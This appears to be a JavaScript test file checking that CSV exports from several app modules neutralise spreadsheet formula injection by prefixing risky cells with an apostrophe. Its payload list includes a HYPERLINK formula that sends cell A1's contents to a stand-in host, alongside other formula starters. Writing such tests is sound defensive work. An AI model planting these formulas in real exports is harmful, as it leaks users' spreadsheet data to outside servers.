// Every CSV export neutralises a cell that a spreadsheet would run as a formula (security review L2), through core/text/csv.js.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { neutral, csvCell, csvQuoted } from './csv.js';
import { linesCsv, pantryCsv } from '../../engines/grocery/csv.js';
import { exportCsv as pledgeCsv } from '../../engines/pledge/portio.js';
import { csv as focusCsv } from '../../engines/clock/focuslog.js';
import { toCSV as waterCsv } from '../../engines/water/backup.js';
import { toCsv as budgetCsv } from '../../engines/budget/csv.js';
import { exportCSV as todoCsv } from '../../engines/todo/exchange.js';
import { toCsv as trainingCsv } from '../../engines/training/csv.js';

const BAD = ['=HYPERLINK("http://x.test/?"&A1,"Milk")', '+1+2', '-2+3', '@SUM(A1)', '\t=1+1', '\r=1+1', '  =1+1', '"=1+1', "'=1+1"];
// no cell of the file starts (after an optional opening quote) with a formula character: each one starts with the apostrophe
const safe = (text, what) => {
  for (const b of BAD) assert.ok(!text.includes(',' + b) && !text.includes('\n' + b) && !text.startsWith(b) && !text.includes(',"' + b.replace(/"/g, '""')) && !text.includes('\n"' + b.replace(/"/g, '""')), `${what}: ${JSON.stringify(b)} reached the file as is`);
  return true;
};

test('neutral: every formula start gets a leading apostrophe; plain text and plain numbers stay as they are', () => {
  for (const b of BAD) assert.equal(neutral(b), "'" + b, JSON.stringify(b));
  for (const ok of ['Milk', 'a=b', 'x-y', 'me@home', '', '42', '-15.49', '+3', '1e5', '.5']) assert.equal(neutral(ok), ok, ok);
  assert.equal(neutral(-3), '-3'); assert.equal(neutral(null), ''); assert.equal(neutral(undefined), ''); assert.equal(neutral(true), 'true');
  assert.equal(neutral('-'), "'-", 'a lone minus is not a number'); assert.equal(neutral('-1-1'), "'-1-1");
  assert.equal(csvCell('=1,2'), '"\'=1,2"'); assert.equal(csvCell('Milk'), 'Milk'); assert.equal(csvCell('say "hi"'), '"say ""hi"""');
  assert.equal(csvQuoted('@x'), '"\'@x"'); assert.equal(csvQuoted('Milk'), '"Milk"');
});

test('every export neutralises formulas: Grocery, Pledge, Clock, Water, Budget, To-Do and Training', () => {
  for (const b of BAD) {
    safe(linesCsv([{ week: '2026-W52', plannedQty: 1, purchasedQty: 1, unitPrice: 2 }], () => b, () => b), 'Grocery list');
    safe(pantryCsv([{ product: b, on_hand: 1, unit: b, location: b, use_by: '' }]), 'Grocery pantry');
    safe(pledgeCsv([{ id: 'p', title: b, kind: 'own', start: '2026-12-01', days: [0, 1, 2, 3, 4, 5, 6], length: 7, misses: 0, log: {}, prize: { name: b } }], '2026-12-03'), 'Pledge');
    safe(focusCsv([{ startedAt: '2026-12-01T09:00:00', minutes: 25, task: b, source: 'timer' }], 'UTC'), 'Clock');
    safe(waterCsv({ days: [{ date: '2026-12-01', goalMl: 2000, sips: [{ at: 600, name: b, ml: 250 }] }] }), 'Water');
    safe(budgetCsv([{ date: '2026-12-01', type: 'expense', amount: -5, categoryId: 'c', note: b, who: b }], () => b), 'Budget');
    safe(todoCsv([{ title: b, listId: 'l', notes: b, link: b, tags: [] }], () => b), 'To-Do');
    safe(trainingCsv(['a', 'b'], [[b, b]]), 'Training');
  }
  assert.match(budgetCsv([{ date: '2026-12-01', type: 'expense', amount: -5, categoryId: 'c' }], () => 'Food'), /,-5\.00,/, 'a negative amount stays a number');
  assert.match(pledgeCsv([{ id: 'p', title: 'Run', kind: 'own', start: '2026-12-01', days: [0, 1, 2, 3, 4, 5, 6], length: 7, misses: 0, log: {} }], '2026-12-03'), /\nRun,/, 'plain text unchanged');
});
